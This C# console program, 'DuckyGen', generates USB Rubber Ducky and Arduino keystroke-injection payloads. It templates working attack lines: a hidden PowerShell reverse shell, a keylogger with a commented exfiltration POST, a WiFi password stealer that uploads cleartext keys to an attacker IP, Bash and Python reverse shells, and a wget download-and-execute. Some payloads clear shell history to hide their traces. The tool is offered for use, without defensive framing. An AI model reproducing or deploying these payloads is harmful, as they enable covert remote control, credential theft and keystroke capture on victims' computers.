using System;
using System.Collections.Generic;
using System.IO;

namespace DuckyGen
{
    // ============================================
    // USB RUBBER DUCKY PAYLOAD GENERATOR v1.0
    // Built by Vinnias Mbuthia (TechGlobal)
    // Portfolio: https://vinnius-portfolio-4bcd.vercel.app/
    // Kenya Government Cybersecurity Division
    // ============================================

    class Program
    {
        static string author = "Vinnias Mbuthia (TechGlobal)";
        static string portfolio = "https://vinnius-portfolio-4bcd.vercel.app/";
        static string version = "1.0.0";

        static void Main(string[] args)
        {
            Console.Title = "DuckyGen - USB Rubber Ducky Payload Generator";
            ShowBanner();

            while (true)
            {
                Console.WriteLine("\n╔══════════════════════════════════════════════╗");
                Console.WriteLine("║           PAYLOAD GENERATOR MENU              ║");
                Console.WriteLine("╠══════════════════════════════════════════════╣");
                Console.WriteLine("║  1. Windows Reverse Shell (PowerShell)        ║");
                Console.WriteLine("║  2. Windows Keylogger (PowerShell)            ║");
                Console.WriteLine("║  3. Windows WiFi Password Stealer             ║");
                Console.WriteLine("║  4. Linux Reverse Shell (Bash)                ║");
                Console.WriteLine("║  5. macOS Reverse Shell (Python)              ║");
                Console.WriteLine("║  6. Cross-Platform Download & Execute         ║");
                Console.WriteLine("║  7. Custom Payload Builder                    ║");
                Console.WriteLine("║  8. Export to Ducky Script (.txt)             ║");
                Console.WriteLine("║  9. Export to Arduino (Malduino)              ║");
                Console.WriteLine("║  10. Exit                                     ║");
                Console.WriteLine("╚══════════════════════════════════════════════╝");
                Console.Write("\n  Choose (1-10): ");

                string choice = Console.ReadLine()?.Trim();

                switch (choice)
                {
                    case "1": GenerateWindowsReverseShell(); break;
                    case "2": GenerateWindowsKeylogger(); break;
                    case "3": GenerateWifiStealer(); break;
                    case "4": GenerateLinuxReverseShell(); break;
                    case "5": GenerateMacReverseShell(); break;
                    case "6": GenerateDownloadExecute(); break;
                    case "7": CustomPayloadBuilder(); break;
                    case "8": ExportToDuckyScript(); break;
                    case "9": ExportToArduino(); break;
                    case "10":
                        Console.WriteLine($"\n  Built by {author}");
                        Console.WriteLine($"  Portfolio: {portfolio}");
                        Console.WriteLine("  Thank you for using DuckyGen!");
                        return;
                    default:
                        Console.WriteLine("  [!] Invalid choice!");
                        break;
                }
            }
        }

        static void ShowBanner()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Cyan;
            Console.WriteLine(@"
╔══════════════════════════════════════════════════╗
║  🦆 DUCKYGEN - USB Rubber Ducky Payload Gen      ║
║  v" + version + @" - Built by " + author + @"              ║
║  Kenya Government Cybersecurity Division         ║
╚══════════════════════════════════════════════════╝
");
            Console.ResetColor();
        }

        static string GetAttackerIP()
        {
            Console.Write("  Enter ATTACKER IP address: ");
            return Console.ReadLine()?.Trim() ?? "192.168.1.100";
        }

        static int GetAttackerPort()
        {
            Console.Write("  Enter ATTACKER port (default 4444): ");
            string port = Console.ReadLine()?.Trim();
            return string.IsNullOrEmpty(port) ? 4444 : int.Parse(port);
        }

        static void SavePayload(string name, string content)
        {
            string dir = "generated_payloads";
            Directory.CreateDirectory(dir);
            string path = Path.Combine(dir, name);
            File.WriteAllText(path, content);
            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine($"\n  [✓] Payload saved to: {path}");
            Console.WriteLine($"  [✓] Copy this file to your Rubber Ducky SD card.");
            Console.ResetColor();
        }

        // ============================================
        // 1. WINDOWS REVERSE SHELL
        // ============================================
        static void GenerateWindowsReverseShell()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  WINDOWS REVERSE SHELL (PowerShell)   ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            string ip = GetAttackerIP();
            int port = GetAttackerPort();

            string payload = $@"REM Windows Reverse Shell - PowerShell
REM Generated by DuckyGen v{version}
REM Target: Windows 10/11

DELAY 1000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -Command ""$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()""
ENTER
DELAY 200
STRING exit
ENTER";

            SavePayload("windows_reverse_shell.txt", payload);
            Console.WriteLine("\n  [*] Start netcat listener: nc -lvnp " + port);
        }

        // ============================================
        // 2. WINDOWS KEYLOGGER
        // ============================================
        static void GenerateWindowsKeylogger()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  WINDOWS KEYLOGGER (PowerShell)       ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            string ip = GetAttackerIP();
            int port = GetAttackerPort();

            string payload = $@"REM Windows Keylogger - PowerShell
REM Generated by DuckyGen v{version}
REM Logs keystrokes and sends to attacker

DELAY 1000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -Command ""$log = '$env:TEMP\winupdate.log';$code = @'' using System;using System.Runtime.InteropServices;public class KB{{[DllImport(""user32.dll"")]public static extern short GetAsyncKeyState(int v);}}''@;Add-Type $code;while($true){{Start-Sleep -Milliseconds 40;$out='';for($i=8;$i -le 255;$i++){{$state=[KB]::GetAsyncKeyState($i);if($state -eq -32767){{$out+=[char]$i}}}}if($out){{$out | Out-File -Append $log}}}}""
ENTER
DELAY 500
STRING exit
ENTER

REM Exfiltration (run separately)
REM powershell -Command ""Invoke-WebRequest -Uri http://{ip}:{port}/ -Method POST -InFile $env:TEMP\winupdate.log""
";
            SavePayload("windows_keylogger.txt", payload);
        }

        // ============================================
        // 3. WIFI PASSWORD STEALER
        // ============================================
        static void GenerateWifiStealer()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  WINDOWS WIFI PASSWORD STEALER        ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            string ip = GetAttackerIP();
            int port = GetAttackerPort();

            string payload = $@"REM Windows WiFi Password Stealer
REM Generated by DuckyGen v{version}
REM Extracts all saved WiFi passwords

DELAY 1000
GUI r
DELAY 500
STRING cmd
CTRL SHIFT ENTER
DELAY 1000
STRING netsh wlan export profile key=clear folder=%TEMP%
ENTER
DELAY 2000
STRING powershell -Command ""$files=Get-ChildItem $env:TEMP\*.xml;$body='';foreach($f in $files){{$body+=[System.IO.File]::ReadAllText($f.FullName)}};Invoke-WebRequest -Uri http://{ip}:{port}/upload -Method POST -Body $body""
ENTER
DELAY 500
STRING exit
ENTER";

            SavePayload("wifi_stealer.txt", payload);
        }

        // ============================================
        // 4. LINUX REVERSE SHELL
        // ============================================
        static void GenerateLinuxReverseShell()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  LINUX REVERSE SHELL (Bash)           ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            string ip = GetAttackerIP();
            int port = GetAttackerPort();

            string payload = $@"REM Linux Reverse Shell - Bash
REM Generated by DuckyGen v{version}
REM Target: Ubuntu/Debian/Parrot/Kali

DELAY 1000
CTRL ALT T
DELAY 500
STRING bash -i >& /dev/tcp/{ip}/{port} 0>&1 &
ENTER
DELAY 200
STRING history -c && exit
ENTER";

            SavePayload("linux_reverse_shell.txt", payload);
        }

        // ============================================
        // 5. macOS REVERSE SHELL
        // ============================================
        static void GenerateMacReverseShell()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  macOS REVERSE SHELL (Python)         ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            string ip = GetAttackerIP();
            int port = GetAttackerPort();

            string payload = $@"REM macOS Reverse Shell - Python
REM Generated by DuckyGen v{version}
REM Target: macOS

DELAY 1000
COMMAND SPACE
DELAY 500
STRING terminal
ENTER
DELAY 500
STRING python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((""{ip}"",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([""/bin/bash"",""-i""])' &
ENTER
DELAY 200
STRING exit
ENTER";

            SavePayload("macos_reverse_shell.txt", payload);
        }

        // ============================================
        // 6. DOWNLOAD & EXECUTE
        // ============================================
        static void GenerateDownloadExecute()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  DOWNLOAD & EXECUTE (Cross-Platform)  ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            Console.Write("  Enter payload URL: ");
            string url = Console.ReadLine()?.Trim() ?? "http://attacker.com/payload.exe";

            string payload = $@"REM Download & Execute Payload
REM Generated by DuckyGen v{version}

REM === WINDOWS ===
REM GUI r
REM STRING powershell -Command ""Invoke-WebRequest -Uri {url} -OutFile $env:TEMP\update.exe;Start-Process $env:TEMP\update.exe""
REM ENTER

REM === LINUX ===
DELAY 1000
CTRL ALT T
DELAY 500
STRING wget -q {url} -O /tmp/.x && chmod +x /tmp/.x && /tmp/.x &
ENTER
DELAY 200
STRING history -c && exit
ENTER";

            SavePayload("download_execute.txt", payload);
        }

        // ============================================
        // 7. CUSTOM PAYLOAD BUILDER
        // ============================================
        static void CustomPayloadBuilder()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  CUSTOM PAYLOAD BUILDER               ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            Console.WriteLine("  Enter your custom payload lines.");
            Console.WriteLine("  Supported commands: DELAY, STRING, ENTER, GUI, CTRL, ALT, TAB, REM");
            Console.WriteLine("  Type 'DONE' on a new line to finish.\n");

            var lines = new List<string>();
            int lineNum = 1;
            while (true)
            {
                Console.Write($"  {lineNum}> ");
                string line = Console.ReadLine();
                if (line?.Trim().ToUpper() == "DONE") break;
                if (!string.IsNullOrEmpty(line))
                {
                    lines.Add(line);
                    lineNum++;
                }
            }

            string payload = string.Join("\n", lines);
            Console.Write("  Save as filename: ");
            string filename = Console.ReadLine()?.Trim() ?? "custom_payload.txt";
            SavePayload(filename, payload);
        }

        // ============================================
        // 8. EXPORT TO DUCKY SCRIPT
        // ============================================
        static void ExportToDuckyScript()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  EXPORT TO DUCKY SCRIPT (.txt)        ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            Console.Write("  Enter payload filename to export: ");
            string filename = Console.ReadLine()?.Trim();

            string dir = "generated_payloads";
            string path = Path.Combine(dir, filename ?? "payload.txt");

            if (File.Exists(path))
            {
                string content = File.ReadAllText(path);
                string duckyPath = Path.Combine(dir, "inject.txt");
                File.WriteAllText(duckyPath, content);
                Console.ForegroundColor = ConsoleColor.Green;
                Console.WriteLine($"\n  [✓] Ducky script exported to: {duckyPath}");
                Console.WriteLine("  [✓] Copy inject.txt to your Rubber Ducky SD card.");
                Console.ResetColor();
            }
            else
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine($"  [!] File not found: {path}");
                Console.ResetColor();
            }
        }

        // ============================================
        // 9. EXPORT TO ARDUINO (Malduino)
        // ============================================
        static void ExportToArduino()
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.WriteLine("\n  ╔══════════════════════════════════════╗");
            Console.WriteLine("  ║  EXPORT TO ARDUINO (Malduino)          ║");
            Console.WriteLine("  ╚══════════════════════════════════════╝\n");
            Console.ResetColor();

            Console.Write("  Enter payload filename to convert: ");
            string filename = Console.ReadLine()?.Trim();

            string dir = "generated_payloads";
            string path = Path.Combine(dir, filename ?? "payload.txt");

            if (File.Exists(path))
            {
                string[] lines = File.ReadAllLines(path);
                var arduinoLines = new List<string>();
                arduinoLines.Add("// Malduino Payload - Generated by DuckyGen");
                arduinoLines.Add("// Built by " + author);
                arduinoLines.Add("");
                arduinoLines.Add("#include <Keyboard.h>");
                arduinoLines.Add("");
                arduinoLines.Add("void setup() {");
                arduinoLines.Add("  Keyboard.begin();");
                arduinoLines.Add("  delay(1000);");

                foreach (string line in lines)
                {
                    string trimmed = line.Trim();
                    if (trimmed.StartsWith("REM") || trimmed.StartsWith("//"))
                        arduinoLines.Add($"  // {trimmed.Substring(3).Trim()}");
                    else if (trimmed.StartsWith("DELAY"))
                    {
                        string delayVal = trimmed.Replace("DELAY", "").Trim();
                        arduinoLines.Add($"  delay({delayVal});");
                    }
                    else if (trimmed.StartsWith("STRING"))
                    {
                        string text = trimmed.Substring(6).Trim();
                        arduinoLines.Add($"  Keyboard.print(\"{text}\");");
                    }
                    else if (trimmed.StartsWith("ENTER"))
                        arduinoLines.Add("  Keyboard.press(KEY_RETURN);\n  Keyboard.releaseAll();");
                    else if (trimmed.Contains("GUI"))
                        arduinoLines.Add("  Keyboard.press(KEY_LEFT_GUI);");
                    else if (trimmed.Contains("CTRL"))
                        arduinoLines.Add("  Keyboard.press(KEY_LEFT_CTRL);");
                    else if (trimmed.Contains("ALT"))
                        arduinoLines.Add("  Keyboard.press(KEY_LEFT_ALT);");
                    else if (trimmed.Contains("TAB"))
                        arduinoLines.Add("  Keyboard.press(KEY_TAB);\n  Keyboard.releaseAll();");
                }

                arduinoLines.Add("  Keyboard.end();");
                arduinoLines.Add("}");
                arduinoLines.Add("");
                arduinoLines.Add("void loop() {");
                arduinoLines.Add("  // Nothing here");
                arduinoLines.Add("}");

                string arduinoPath = Path.Combine(dir, "malduino.ino");
                File.WriteAllLines(arduinoPath, arduinoLines);
                Console.ForegroundColor = ConsoleColor.Green;
                Console.WriteLine($"\n  [✓] Arduino sketch exported to: {arduinoPath}");
                Console.WriteLine("  [✓] Upload to your Arduino/Malduino board.");
                Console.ResetColor();
            }
            else
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine($"  [!] File not found: {path}");
                Console.ResetColor();
            }
        }
    }
}
